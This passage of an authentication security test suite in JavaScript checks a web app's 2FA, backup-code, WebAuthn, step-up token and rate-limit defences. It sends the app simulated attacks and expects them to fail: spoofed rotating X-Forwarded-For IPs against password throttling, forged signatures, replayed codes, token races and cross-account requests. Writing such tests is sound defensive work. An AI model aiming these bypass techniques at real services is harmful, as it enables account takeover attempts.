        `pre=${dmPre.status}, mm=${dmMismatch.status}, req=${dmNoOtp.status}, miss=${dmMissingOtp.status}, badOtp=${dmWrongOtp.status}/${dmWrongOtp.json?.invalidOtp}, race=${dmRace.map(r => r.status).join(',')}, rereg=${dmReReg.status}/${dmReReg.user?.id !== dm.user.id}`);
    
      // 2.31 Password throttle across rotating IPs on sensitive endpoints
      const thrU = await registerApiUser(base, { displayName: 'ThrottleU', username: `thru_${runId}`, email: `thru_${runId}@gmail.com`, password: 'Thru#StrongPass1' });
      const thrResults = [];
      const thrEndpoints = [
        ['/api/auth/send-email-change-otp', { newEmail: `thr_new_${runId}@gmail.com`, password: 'Wrong' }],
        ['/api/auth/update-profile', { username: `thr_un_${runId}`, password: 'Wrong' }],
        ['/api/auth/delete-account/request-otp', { userId: thrU.user.id, password: 'Wrong' }],
        ['/api/auth/delete-account', { userId: thrU.user.id, password: 'Wrong' }],
        ['/api/auth/webauthn-register', { password: 'Wrong', credentialId: 'c', publicKeySpki: 'k', signature: 's' }]
      ];
      for (const [ep, payload] of thrEndpoints) {
        const attempts = [];
        let fifthLocked = false;
        for (let i = 1; i <= 5; i++) {
          const r = await req(base, 'POST', ep, payload, { Cookie: thrU.cookie, 'X-Forwarded-For': `198.51.100.${100 + i}` });
          attempts.push(r);
          if (i === 5) fifthLocked = r.status === 429 && r.json?.rateLimitExceeded === true;
        }
        const exactOk = attempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidPassword === true) && fifthLocked;
        thrResults.push(`${ep.split('/').pop()}=${exactOk}(${attempts.map(r => r.status).join(',')})`);
      }
      record('2.31-throttles', 2, thrResults.every(x => x.includes('=true(')),
        'قفل محاولات كلمة السر الخاطئة عند المحاولة الخامسة عبر IPs متغيرة على المسارات الحساسة الخمسة',
        thrResults.join(', '));
    
      // 7.8 / 7.11 Delete account with 2FA + Email OTP + Password (wrong 2FA keeps account intact!)
      const d2del = await registerVerifiedApiUser(base, { displayName: 'Del2FA', username: `del2fa_${runId}`, email: `del2fa_${runId}@gmail.com`, password: 'Del2fa#StrongPass1' });
      const d2delSetup = await req(base, 'POST', '/api/auth/2fa/setup', { password: 'Del2fa#StrongPass1' }, { Cookie: d2del.cookie });
      await req(base, 'POST', '/api/auth/2fa/enable', { password: 'Del2fa#StrongPass1', totpCode: generateCurrentTotp(d2delSetup.json?.secret, -1) }, { Cookie: d2del.cookie });
      const d2delOtp = await req(base, 'POST', '/api/auth/delete-account/request-otp', { userId: d2del.user.id, password: 'Del2fa#StrongPass1' });
      const d2delNo2fa = await req(base, 'POST', '/api/auth/delete-account', { userId: d2del.user.id, password: 'Del2fa#StrongPass1', otpCode: d2delOtp.json?.devPreviewCode });
      const d2delWrong2fa = await req(base, 'POST', '/api/auth/delete-account', { userId: d2del.user.id, password: 'Del2fa#StrongPass1', otpCode: d2delOtp.json?.devPreviewCode, totpCode: '000000' });
      const d2delStillAlive = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: d2del.cookie });
      const d2delOk = await req(base, 'POST', '/api/auth/delete-account', { userId: d2del.user.id, password: 'Del2fa#StrongPass1', otpCode: d2delOtp.json?.devPreviewCode, totpCode: generateCurrentTotp(d2delSetup.json?.secret, 0) });
      // 7.9 After email change, delete preflight points strictly to NEW email (distinct 2-char prefixes: old vs new)
      const dChgU = await registerApiUser(base, { displayName: 'DelNewEm', username: `delne_${runId}`, email: `oldne_${runId}@gmail.com`, password: 'DelNe#StrongPass1' });
      const dChgReq = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `newne_${runId}@gmail.com`, password: 'DelNe#StrongPass1' }, { Cookie: dChgU.cookie });
      await req(base, 'POST', '/api/auth/change-email/confirm', { newEmail: `newne_${runId}@gmail.com`, otpCode: dChgReq.json?.devPreviewCode }, { Cookie: dChgU.cookie });
      const dChgPre = await req(base, 'POST', '/api/auth/delete-account/preflight', { userId: dChgU.user.id });
      record('7.8/7.9/7.11', 7,
        d2delNo2fa.status === 401 && d2delNo2fa.json?.requires2FA === true &&
        d2delWrong2fa.status === 401 && d2delWrong2fa.json?.requires2FA === true && d2delWrong2fa.json?.invalidOtp === true &&
        d2delStillAlive.status === 200 && d2delOk.status === 200 &&
        dChgPre.status === 200 && String(dChgPre.json?.maskedEmail || '').startsWith('ne***@'),
        'حذف الحساب بوجود 2FA+OTP+كلمة سر، سلامة الحساب ورمز البريد عند غياب أو خطأ 2FA، وتوجيه preflight للبريد الجديد بعد تغييره',
        `no2fa=${d2delNo2fa.status}, wrong2fa=${d2delWrong2fa.status}/${d2delWrong2fa.json?.invalidOtp}, alive=${d2delStillAlive.status}, ok=${d2delOk.status}, maskedNew=${dChgPre.json?.maskedEmail}`);
    
      // 2.36 Full guards on all 3 2FA routes (unauth 401, honeypot 403, cross-userId 403)
      const t2Unauth = await Promise.all([
        req(base, 'POST', '/api/auth/2fa/setup', {}),
        req(base, 'POST', '/api/auth/2fa/enable', {}),
        req(base, 'POST', '/api/auth/2fa/disable', {})
      ]);
      const t2Hp = await Promise.all([
        req(base, 'POST', '/api/auth/2fa/setup', { fax_number: 'bot' }, { Cookie: prefA.cookie }),
        req(base, 'POST', '/api/auth/2fa/enable', { hp_website: 'bot' }, { Cookie: prefA.cookie }),
        req(base, 'POST', '/api/auth/2fa/disable', { company_fax_number: 'bot' }, { Cookie: prefA.cookie })
      ]);
      const t2Cross = await req(base, 'POST', '/api/auth/2fa/setup', { userId: prefB.user.id, password: 'StrongPassword#123' }, { Cookie: prefA.cookie });
      record('2.36-2fa-guards', 2,
        t2Unauth.every(r => r.status === 401) && t2Hp.every(r => r.status === 403 && r.json?.isBot === true) && t2Cross.status === 403 && !t2Cross.json?.isBot,
        'حماية مسارات المصادقة الثنائية الثلاثة (غير المصادق وHoneypot) ورفض استهداف حساب آخر في setup',
        `unauth=${t2Unauth.map(r => r.status).join(',')}, hp=${t2Hp.map(r => `${r.status}/${r.json?.isBot}`).join(',')}, cross=${t2Cross.status}/bot=${Boolean(t2Cross.json?.isBot)}`);
    
      // 7.28 /api/test/delete-user
      const testDelU = await registerApiUser(base, { displayName: 'TestDel', username: `td_${runId}`, email: `td_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const tdUnauth = await req(base, 'POST', '/api/test/delete-user', { userId: testDelU.user.id });
      const tdAuth = await req(base, 'POST', '/api/test/delete-user', { userId: testDelU.user.id }, { 'x-live-test-secret': TEST_SECRET });
      const tdMeAfter = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: testDelU.cookie });
      record('7.28', 7, tdUnauth.status === 403 && tdAuth.status === 200 && tdAuth.json?.deleted === true && tdMeAfter.status === 401,
        'مسار /api/test/delete-user يتطلب مفتاح الاختبار السري في dev ويحذف الحساب وجلسته فعلياً', `unauth=${tdUnauth.status}, auth=${tdAuth.status}, meAfter=${tdMeAfter.status}`);
    
      // =========================================================================
      // SECTION 8: Full 2FA Lifecycle, Backup Codes, TOTP Replay, Step-Up, WebAuthn ECDSA
      // =========================================================================
      const sU = await registerVerifiedApiUser(base, { displayName: 'Sec User', username: `secu_${runId}`, email: `secu_${runId}@gmail.com`, password: 'Sec#StrongPass1' });
      const sU2 = await registerApiUser(base, { displayName: 'Sec User2', username: `secu2_${runId}`, email: `secu2_${runId}@gmail.com`, password: 'Sec#StrongPass2' });
    
      // 8.9 / 8.12 / 8.20 2FA setup -> reject client secret -> enable -> 8 backup codes -> replay TOTP blocked -> backup login -> regenerate -> reset-pw keeps OTP on wrong 2FA
      const setupBadSpace = await req(base, 'POST', '/api/auth/2fa/setup', { password: 'Sec#StrongPass1 ' }, { Cookie: sU.cookie });
      const setup1 = await req(base, 'POST', '/api/auth/2fa/setup', { password: 'Sec#StrongPass1' }, { Cookie: sU.cookie });
      const setup2 = await req(base, 'POST', '/api/auth/2fa/setup', { password: 'Sec#StrongPass2' }, { Cookie: sU2.cookie });
      const secret1 = setup1.json?.secret || '';
      const secret2 = setup2.json?.secret || '';
      const enableClientSecret = await req(base, 'POST', '/api/auth/2fa/enable', { password: 'Sec#StrongPass1', secret: 'JBSWY3DPEHPK3PXP', totpCode: generateCurrentTotp('JBSWY3DPEHPK3PXP') }, { Cookie: sU.cookie });
      const msLeftInTotpWindow = 30000 - (Date.now() % 30000);
      if (msLeftInTotpWindow < 2500) {
        await new Promise(r => setTimeout(r, msLeftInTotpWindow + 100));
      }
      const replayTotpCode = generateCurrentTotp(secret1, -1);
      const currentTotpCode = generateCurrentTotp(secret1, 0);
      const enableOk = await req(base, 'POST', '/api/auth/2fa/enable', { password: 'Sec#StrongPass1', totpCode: replayTotpCode }, { Cookie: sU.cookie });
      const backupCodes = enableOk.json?.backupCodes || [];
      const meAfter2fa = await req(base, 'GET', '/api/auth/me', undefined, { Cookie: sU.cookie });
      const loginNo2fa = await req(base, 'POST', '/api/auth/login', { identifier: sU.user.username, password: 'Sec#StrongPass1' });
      const loginReplayTotp = await req(base, 'POST', '/api/auth/login', { identifier: sU.user.username, password: 'Sec#StrongPass1', totpCode: replayTotpCode });
      const loginBackupOk = await req(base, 'POST', '/api/auth/login', { identifier: sU.user.username, password: 'Sec#StrongPass1', backupCode: backupCodes[0] });
      const loginBackupReplay = await req(base, 'POST', '/api/auth/login', { identifier: sU.user.username, password: 'Sec#StrongPass1', backupCode: backupCodes[0] });
      const regenOk = await req(base, 'POST', '/api/auth/2fa/backup-codes/regenerate', { password: 'Sec#StrongPass1', totpCode: currentTotpCode }, { Cookie: sU.cookie });
      const regenBadPwd = await req(base, 'POST', '/api/auth/2fa/backup-codes/regenerate', { password: 'WrongPassword!', totpCode: currentTotpCode }, { Cookie: sU.cookie });
      const regenBadTotp = await req(base, 'POST', '/api/auth/2fa/backup-codes/regenerate', { password: 'Sec#StrongPass1', totpCode: '000000' }, { Cookie: sU.cookie });
      const regenNoTotp = await req(base, 'POST', '/api/auth/2fa/backup-codes/regenerate', { password: 'Sec#StrongPass1' }, { Cookie: sU.cookie });
      const oldBackupAfterRegen = await req(base, 'POST', '/api/auth/login', { identifier: sU.user.username, password: 'Sec#StrongPass1', backupCode: backupCodes[1] });
      const disableNoTotp = await req(base, 'POST', '/api/auth/2fa/disable', { password: 'Sec#StrongPass1' }, { Cookie: sU.cookie });
      record('2.24/8.9/8.12/8.20/8.24', 8,
        setupBadSpace.status === 401 && setupBadSpace.json?.invalidPassword === true &&
        setup1.status === 200 && setup2.status === 200 && Boolean(secret1) && Boolean(secret2) && secret1 !== secret2 &&
        enableClientSecret.status === 400 && enableOk.status === 200 && backupCodes.length === 8 &&
        !('twoFactorBackupCodes' in (meAfter2fa.json?.user || {})) && !('twoFactorSecret' in (meAfter2fa.json?.user || {})) &&
        loginNo2fa.status === 401 && loginNo2fa.json?.requires2FA === true &&
        loginReplayTotp.status === 401 && loginReplayTotp.json?.requires2FA === true && loginReplayTotp.json?.invalidOtp === true && String(loginReplayTotp.json?.message || '').includes('مسبقاً') &&
        loginBackupOk.status === 200 && loginBackupReplay.status === 401 && loginBackupReplay.json?.requires2FA === true && loginBackupReplay.json?.invalidOtp === true &&
        regenOk.status === 200 && Array.isArray(regenOk.json?.backupCodes) && regenOk.json.backupCodes.length === 8 && regenOk.json.backupCodes.every(c => !backupCodes.includes(c)) &&
        oldBackupAfterRegen.status === 401 && oldBackupAfterRegen.json?.requires2FA === true && oldBackupAfterRegen.json?.invalidOtp === true &&
        regenBadPwd.status === 401 && regenBadPwd.json?.invalidPassword === true &&
        regenBadTotp.status === 401 && regenBadTotp.json?.requires2FA === true && regenBadTotp.json?.invalidOtp === true &&
        regenNoTotp.status === 401 && regenNoTotp.json?.requires2FA === true &&
        disableNoTotp.status === 401 && disableNoTotp.json?.requires2FA === true,
        'دورة حياة 2FA الكاملة (سر فريد، منع سر العميل، منع Replay، 8 رموز استرداد أحادية، إعادة توليد وحمايتها، تعطيل مشروط)',
        `space=${setupBadSpace.status}/${setupBadSpace.json?.invalidPassword}, s2=${setup2.status}/${Boolean(secret2) && secret1 !== secret2}, cliSec=${enableClientSecret.status}, en=${enableOk.status}/${backupCodes.length}, replay=${loginReplayTotp.status}/${String(loginReplayTotp.json?.message || '').includes('مسبقاً')}, bk=${loginBackupOk.status}/${loginBackupReplay.status}, regen=${regenOk.status}/${regenBadPwd.status}/${regenBadTotp.status}/${regenNoTotp.status}/${oldBackupAfterRegen.status}, dis=${disableNoTotp.status}/${disableNoTotp.json?.requires2FA}`);
    
      // 8.9/8.20-disable-and-locks: Successful 2FA disable + 5-fail lockouts on setup/enable/disable
      const tfaDisU = await registerVerifiedApiUser(base, { displayName: 'TfaDis', username: `tfadis_${runId}`, email: `tfadis_${runId}@gmail.com`, password: 'TfaDis#Pass1' });
      const tfaDisSetup = await req(base, 'POST', '/api/auth/2fa/setup', { password: 'TfaDis#Pass1' }, { Cookie: tfaDisU.cookie });
      await req(base, 'POST', '/api/auth/2fa/enable', { password: 'TfaDis#Pass1', totpCode: generateCurrentTotp(tfaDisSetup.json?.secret, -1) }, { Cookie: tfaDisU.cookie });
      const tfaDisOk = await req(base, 'POST', '/api/auth/2fa/disable', { password: 'TfaDis#Pass1', totpCode: generateCurrentTotp(tfaDisSetup.json?.secret, 0) }, { Cookie: tfaDisU.cookie });
      const tfaLoginAfterDis = await req(base, 'POST', '/api/auth/login', { identifier: tfaDisU.user.username, password: 'TfaDis#Pass1' });
      // Throttle lockout on 2fa/setup, 2fa/enable, 2fa/disable (exact 5th attempt)
      const tfaLockU = await registerApiUser(base, { displayName: 'TfaLock', username: `tfalck_${runId}`, email: `tfalck_${runId}@gmail.com`, password: 'TfaLock#Pass1' });
      const setupAttempts = [];
      for (let i = 0; i < 5; i++) {
        setupAttempts.push(await req(base, 'POST', '/api/auth/2fa/setup', { password: 'Wrong' }, { Cookie: tfaLockU.cookie }));
      }
      const setupLocked = setupAttempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidPassword === true) && setupAttempts[4].status === 429 && setupAttempts[4].json?.rateLimitExceeded === true;
      const tfaEnLockU = await registerApiUser(base, { displayName: 'TfaEnLock', username: `tfaelck_${runId}`, email: `tfaelck_${runId}@gmail.com`, password: 'TfaEnLock#Pass1' });
      await req(base, 'POST', '/api/auth/2fa/setup', { password: 'TfaEnLock#Pass1' }, { Cookie: tfaEnLockU.cookie });
      const enableAttempts = [];
      for (let i = 0; i < 5; i++) {
        enableAttempts.push(await req(base, 'POST', '/api/auth/2fa/enable', { password: 'TfaEnLock#Pass1', totpCode: '000000' }, { Cookie: tfaEnLockU.cookie }));
      }
      const enableLocked = enableAttempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidOtp === true) && enableAttempts[4].status === 429 && enableAttempts[4].json?.rateLimitExceeded === true;
      const disableAttempts = [];
      for (let i = 0; i < 5; i++) {
        disableAttempts.push(await req(base, 'POST', '/api/auth/2fa/disable', { password: 'Wrong' }, { Cookie: tfaEnLockU.cookie }));
      }
      const disableLocked = disableAttempts.slice(0, 4).every(r => r.status === 401 && r.json?.invalidPassword === true) && disableAttempts[4].status === 429 && disableAttempts[4].json?.rateLimitExceeded === true;
      record('8.9/8.20-disable-locks', 8,
        tfaDisOk.status === 200 && tfaDisOk.json?.twoFactorEnabled === false && tfaLoginAfterDis.status === 200 &&
        setupLocked && enableLocked && disableLocked,
        'تعطيل 2FA بنجاح (دخول بدون TOTP لاحقاً) وقفل المحاولة الـ 5 بالضبط على setup وenable وdisable',
        `dis=${tfaDisOk.status}, loginAfter=${tfaLoginAfterDis.status}, setup=${setupAttempts.map(r => r.status).join(',')}, enable=${enableAttempts.map(r => r.status).join(',')}, disable=${disableAttempts.map(r => r.status).join(',')}`);
    
      // 5.17 / 5.34 Wrong 2FA on reset-password-with-otp does NOT burn OTP
      const r2faSend = await req(base, 'POST', '/api/auth/send-reset-otp', { email: sU.user.email });
      const r2faWrong = await req(base, 'POST', '/api/auth/reset-password-with-otp', {
        email: sU.user.email,
        otpCode: r2faSend.json?.devPreviewCode,
        newPassword: 'Sec#NewResetPass2',
        totpCode: '000000'
      });
      const r2faRight = await req(base, 'POST', '/api/auth/reset-password-with-otp', {
        email: sU.user.email,
        otpCode: r2faSend.json?.devPreviewCode,
        newPassword: 'Sec#NewResetPass2',
        backupCode: regenOk.json?.backupCodes?.[0]
      });
      record('5.17/5.34', 5, r2faWrong.status === 401 && r2faWrong.json?.requires2FA === true && r2faWrong.json?.invalidOtp === true && r2faRight.status === 200,
        'عدم استهلاك رمز OTP عند فشل رمز 2FA أثناء إعادة تعيين كلمة السر',
        `wrong2fa=${r2faWrong.status}/${r2faWrong.json?.invalidOtp}, rightAfter=${r2faRight.status}`);
    
      // 8.2 / 8.3 / 8.4 / 8.5 / 8.10 PIN/Pattern min 4, WebAuthn ECDSA P-256 real signature + Step-Up single-use/race
      const suUser = await registerApiUser(base, { displayName: 'StepUp User', username: `su_${runId}`, email: `su_${runId}@gmail.com`, password: 'StepUp#Password1' });
      const badPin3 = await req(base, 'POST', '/api/auth/update-profile', { password: 'StepUp#Password1', pinCode: '123' }, { Cookie: suUser.cookie });
      const badPat3 = await req(base, 'POST', '/api/auth/update-profile', { password: 'StepUp#Password1', patternPath: '0-1-2' }, { Cookie: suUser.cookie });
      const badBio = await req(base, 'POST', '/api/auth/update-profile', { password: 'StepUp#Password1', biometricsEnabled: true }, { Cookie: suUser.cookie });
      const saveLocks = await req(base, 'POST', '/api/auth/update-profile', { password: 'StepUp#Password1', pinCode: '7391', patternPath: '0-1-2-5' }, { Cookie: suUser.cookie });
    
      // WebAuthn real ECDSA P-256 keypair
      const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
      const spkiB64 = publicKey.export({ type: 'spki', format: 'der' }).toString('base64');
      const waCh = await req(base, 'POST', '/api/auth/webauthn-challenge', {}, { Cookie: suUser.cookie });
      const chBuf = Buffer.from(waCh.json?.challenge || '', 'utf8');
      const realSig = crypto.sign('sha256', chBuf, privateKey).toString('base64');
      const fakeSig = Buffer.from('forged_ecdsa_sig').toString('base64');
      const waBadSpace = await req(base, 'POST', '/api/auth/webauthn-register', { password: 'StepUp#Password1 ', credentialId: 'cred_1', publicKeySpki: spkiB64, signature: realSig }, { Cookie: suUser.cookie });
      const waForged = await req(base, 'POST', '/api/auth/webauthn-register', { password: 'StepUp#Password1', credentialId: 'cred_1', publicKeySpki: spkiB64, signature: fakeSig }, { Cookie: suUser.cookie });
      // Request fresh challenge because forged consumed previous challenge (single-use!)
      const waCh2 = await req(base, 'POST', '/api/auth/webauthn-challenge', {}, { Cookie: suUser.cookie });
      const realSig2 = crypto.sign('sha256', Buffer.from(waCh2.json?.challenge || '', 'utf8'), privateKey).toString('base64');
      const waOk = await req(base, 'POST', '/api/auth/webauthn-register', { password: 'StepUp#Password1', credentialId: 'cred_1', publicKeySpki: spkiB64, signature: realSig2 }, { Cookie: suUser.cookie });
      const waSpoofId = await req(base, 'POST', '/api/auth/update-profile', { password: 'StepUp#Password1', webauthnCredentialId: 'cred_hijack' }, { Cookie: suUser.cookie });
    
      // 8.10-p1363 IEEE-P1363 raw 64-byte ECDSA P-256 signature accepted by webauthn-register
      const waCh3 = await req(base, 'POST', '/api/auth/webauthn-challenge', {}, { Cookie: suUser.cookie });
      const p1363SigBuf = crypto.sign('sha256', Buffer.from(waCh3.json?.challenge || '', 'utf8'), { key: privateKey, dsaEncoding: 'ieee-p1363' });
      const waP1363Ok = await req(base, 'POST', '/api/auth/webauthn-register', { password: 'StepUp#Password1', credentialId: 'cred_p1363', publicKeySpki: spkiB64, signature: p1363SigBuf.toString('base64') }, { Cookie: suUser.cookie });
      record('8.10-p1363', 8, p1363SigBuf.length === 64 && waP1363Ok.status === 200 && waP1363Ok.json?.biometricsEnabled === true,
        'قبول توقيع WebAuthn ECDSA P-256 بصيغة IEEE-P1363 الخام (64 بايت)',
        `len=${p1363SigBuf.length}, status=${waP1363Ok.status}`);
    
      // Step-Up verify + concurrent consume race (only 1 succeeds!)
      const suPatOk = await req(base, 'POST', '/api/auth/verify-step-up', { patternPath: '0-1-2-5', action: 'DELETE_ACCOUNT' }, { Cookie: suUser.cookie });
      const suRace = await Promise.all([
        req(base, 'POST', '/api/auth/consume-step-up', { stepUpToken: suPatOk.json?.stepUpToken, action: 'DELETE_ACCOUNT' }, { Cookie: suUser.cookie }),
        req(base, 'POST', '/api/auth/consume-step-up', { stepUpToken: suPatOk.json?.stepUpToken, action: 'DELETE_ACCOUNT' }, { Cookie: suUser.cookie })
      ]);
      const suBadAct = await req(base, 'POST', '/api/auth/verify-step-up', { pinCode: '7391', action: 'INVALID_ACTION' }, { Cookie: suUser.cookie });
      // 8.5 / 8.10 Step-Up actionMismatch, tokenAlreadyConsumed, tokenInvalid & 8.8 global throttle across rotating IPs
      const suChgPw = await req(base, 'POST', '/api/auth/verify-step-up', { pinCode: '7391', action: 'CHANGE_PASSWORD' }, { Cookie: suUser.cookie });
      const suMismatch = await req(base, 'POST', '/api/auth/consume-step-up', { stepUpToken: suChgPw.json?.stepUpToken, action: 'DELETE_ACCOUNT' }, { Cookie: suUser.cookie });
      const suReused = await req(base, 'POST', '/api/auth/consume-step-up', { stepUpToken: suPatOk.json?.stepUpToken, action: 'DELETE_ACCOUNT' }, { Cookie: suUser.cookie });
      const suInvalid = await req(base, 'POST', '/api/auth/consume-step-up', { stepUpToken: 'sc_su_invalid', action: 'DELETE_ACCOUNT' }, { Cookie: suUser.cookie });
      // Verify direct password change enforces Step-Up when lock is enabled, then succeeds with CHANGE_PASSWORD token (5.32)
      const suNoPwToken = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'StepUp#Password1', newPassword: 'StepUp#Password2' }, { Cookie: suUser.cookie });
      const suPwChanged = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'StepUp#Password1', newPassword: 'StepUp#Password2', stepUpToken: suChgPw.json?.stepUpToken }, { Cookie: suUser.cookie });
      const rawSuCookie2 = extractCookie(suPwChanged.res, 'sc_session');
      const suPwRotated = Boolean(rawSuCookie2) && rawSuCookie2 !== suUser.cookie;
      // 8.8 verify-step-up global throttle across rotating IPs (exact 5th attempt)
      const suAttempts = [];
      for (let i = 1; i <= 5; i++) {
        suAttempts.push(await req(base, 'POST', '/api/auth/verify-step-up', { pinCode: '0000', action: 'DELETE_ACCOUNT' }, { Cookie: rawSuCookie2, 'X-Forwarded-For': `198.51.100.${200 + i}` }));
      }
      const suHit429 = suAttempts.slice(0, 4).every(r => r.status === 401 && String(r.json?.message || '').includes('غير صحيحة')) && suAttempts[4].status === 429 && suAttempts[4].json?.rateLimitExceeded === true;
      record('8.2-8.5/8.8/8.10/8.24', 8,
        badPin3.status === 400 && badPat3.status === 400 && badBio.status === 400 && saveLocks.status === 200 &&
        waBadSpace.status === 401 && waBadSpace.json?.invalidPassword === true && waForged.status === 401 && waForged.json?.invalidSignature === true && waOk.status === 200 && waSpoofId.status === 400 && waSpoofId.json?.webauthnRegistrationRequired === true &&
        suPatOk.status === 200 && suPatOk.json?.expiresInSeconds === 300 &&
        suRace.filter(r => r.status === 200).length === 1 && suRace.filter(r => r.status === 401 && r.json?.tokenAlreadyConsumed === true).length === 1 &&
        suBadAct.status === 400 &&
        suMismatch.status === 403 && suMismatch.json?.actionMismatch === true &&
        suReused.status === 401 && suReused.json?.tokenAlreadyConsumed === true &&
        suInvalid.status === 401 && suInvalid.json?.tokenInvalid === true &&
        suNoPwToken.status === 403 && suNoPwToken.json?.stepUpRequired === true && suNoPwToken.json?.action === 'CHANGE_PASSWORD' &&
        suPwChanged.status === 200 && suPwRotated && suHit429,
        'قفل PIN/النمط، WebAuthn ECDSA P-256، Step-Up (TTL 300s، سباق، actionMismatch، استهلاك مكرر، إلزام تغيير كلمة السر مع تدوير الجلسة، قفل عالمي)',
        `pin3=${badPin3.status}, wa=${waBadSpace.status}/${waBadSpace.json?.invalidPassword}/${waForged.status}/${waForged.json?.invalidSignature}/${waOk.status}/${waSpoofId.json?.webauthnRegistrationRequired}, race=${suRace.map(r => `${r.status}/${r.json?.tokenAlreadyConsumed ?? ''}`).join(',')}, mm=${suMismatch.status}, reused=${suReused.status}, inv=${suInvalid.status}, noSu=${suNoPwToken.status}/${suNoPwToken.json?.stepUpRequired}, pwSu=${suPwChanged.status}/rot=${suPwRotated}, su429=${suHit429}`);
    
      // 5.9/5.24 Direct password change with 2FA enabled requires TOTP/backup code & 8.18 TOTP window rejects out-of-range steps (-3/+3)
      const d2fa = await registerApiUser(base, { displayName: 'Dir2FA', username: `d2fa_${runId}`, email: `d2fa_${runId}@gmail.com`, password: 'D2fa#Password1' });
      const d2Setup = await req(base, 'POST', '/api/auth/2fa/setup', { password: 'D2fa#Password1' }, { Cookie: d2fa.cookie });
      await req(base, 'POST', '/api/auth/2fa/enable', { password: 'D2fa#Password1', totpCode: generateCurrentTotp(d2Setup.json?.secret, -1) }, { Cookie: d2fa.cookie });
      const d2Fail = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'D2fa#Password1', newPassword: 'D2fa#Password2' }, { Cookie: d2fa.cookie });
      const d2FarPast = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'D2fa#Password1', newPassword: 'D2fa#Password2', totpCode: generateCurrentTotp(d2Setup.json?.secret, -3) }, { Cookie: d2fa.cookie });
      const d2FarFuture = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'D2fa#Password1', newPassword: 'D2fa#Password2', totpCode: generateCurrentTotp(d2Setup.json?.secret, 3) }, { Cookie: d2fa.cookie });
      const d2Ok = await req(base, 'POST', '/api/auth/change-password', { oldPassword: 'D2fa#Password1', newPassword: 'D2fa#Password2', totpCode: generateCurrentTotp(d2Setup.json?.secret, 0) }, { Cookie: d2fa.cookie });
      record('5.9/5.24/8.18', 5,
        d2Fail.status === 401 && d2Fail.json?.requires2FA === true &&
        d2FarPast.status === 401 && d2FarPast.json?.requires2FA === true && d2FarPast.json?.invalidOtp === true &&
        d2FarFuture.status === 401 && d2FarFuture.json?.requires2FA === true && d2FarFuture.json?.invalidOtp === true &&
        d2Ok.status === 200,
        'تغيير كلمة المرور المباشر يتطلب رمز 2FA صحيح ورفض رموز TOTP خارج النافذة الزمنية (-3/+3)',
        `no2fa=${d2Fail.status}, past=${d2FarPast.status}/${d2FarPast.json?.invalidOtp}, fut=${d2FarFuture.status}/${d2FarFuture.json?.invalidOtp}, ok=${d2Ok.status}`);
    
      // 5.32 Direct alias /api/auth/change-password-direct enforces 2FA identically
      const d2AliasNoTotp = await req(base, 'POST', '/api/auth/change-password-direct', { oldPassword: 'D2fa#Password2', newPassword: 'D2fa#Password3' }, { Cookie: extractCookie(d2Ok.res, 'sc_session') || d2fa.cookie });
      record('5.32', 5, d2AliasNoTotp.status === 401 && d2AliasNoTotp.json?.requires2FA === true,
        'إلزام رمز 2FA على المسار البديل /api/auth/change-password-direct أيضاً',
        `status=${d2AliasNoTotp.status}, requires2FA=${d2AliasNoTotp.json?.requires2FA}`);
    
      // 4.7 Step-Up required on email change when PIN/pattern lock is enabled (and wrong action rejected)
      const suEmU = await registerApiUser(base, { displayName: 'EmailSU', username: `emsu_${runId}`, email: `emsu_${runId}@gmail.com`, password: 'EmSu#Password1' });
      await req(base, 'POST', '/api/auth/update-profile', { password: 'EmSu#Password1', pinCode: '6428' }, { Cookie: suEmU.cookie });
      const emNoSu = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `emsu_n_${runId}@gmail.com`, password: 'EmSu#Password1' }, { Cookie: suEmU.cookie });
      const emWrongAct = await req(base, 'POST', '/api/auth/verify-step-up', { pinCode: '6428', action: 'DELETE_ACCOUNT' }, { Cookie: suEmU.cookie });
      const emBadSu = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `emsu_n_${runId}@gmail.com`, password: 'EmSu#Password1', stepUpToken: emWrongAct.json?.stepUpToken }, { Cookie: suEmU.cookie });
      const emGoodAct = await req(base, 'POST', '/api/auth/verify-step-up', { pinCode: '6428', action: 'CHANGE_EMAIL' }, { Cookie: suEmU.cookie });
      const emOkSu = await req(base, 'POST', '/api/auth/change-email/request-otp', { newEmail: `emsu_n_${runId}@gmail.com`, password: 'EmSu#Password1', stepUpToken: emGoodAct.json?.stepUpToken }, { Cookie: suEmU.cookie });
      record('4.7', 4,
        emNoSu.status === 403 && emNoSu.json?.stepUpRequired === true &&
        emBadSu.status === 403 && emBadSu.json?.actionMismatch === true &&
        emOkSu.status === 200,
        'اشتراط رمز Step-Up الخاص بإجراء CHANGE_EMAIL عند تفعيل قفل الأمان ورفض الرمز المخصص لإجراء آخر',
        `noSu=${emNoSu.status}/${emNoSu.json?.stepUpRequired}, badSu=${emBadSu.status}/${emBadSu.json?.actionMismatch}, okSu=${emOkSu.status}`);
    
      // 4.20 Alias /api/auth/verify-email-change enforces honeypot & rejects mismatched newEmail cleanly
      const vEmHp = await req(base, 'POST', '/api/auth/verify-email-change', { fax_number: 'bot', otpCode: '123456' }, { Cookie: suEmU.cookie });
      const vEmMismatch = await req(base, 'POST', '/api/auth/verify-email-change', { newEmail: `wrong_${runId}@gmail.com`, otpCode: emOkSu.json?.devPreviewCode }, { Cookie: suEmU.cookie });
      record('4.20', 4,
        vEmHp.status === 403 && vEmHp.json?.isBot === true &&
        vEmMismatch.status === 400 && String(vEmMismatch.json?.message || '').includes('لا يطابق'),
        'حماية المسار البديل /api/auth/verify-email-change من مصيدة البوت وعدم تطابق البريد الجديد',
        `hp=${vEmHp.status}, mismatch=${vEmMismatch.status}`);
    
      // 1.11 Owner checking their own email via check-availability does NOT conflict with self + taken username independent from free email
      const ownHs = await req(base, 'POST', '/api/auth/handshake', {});
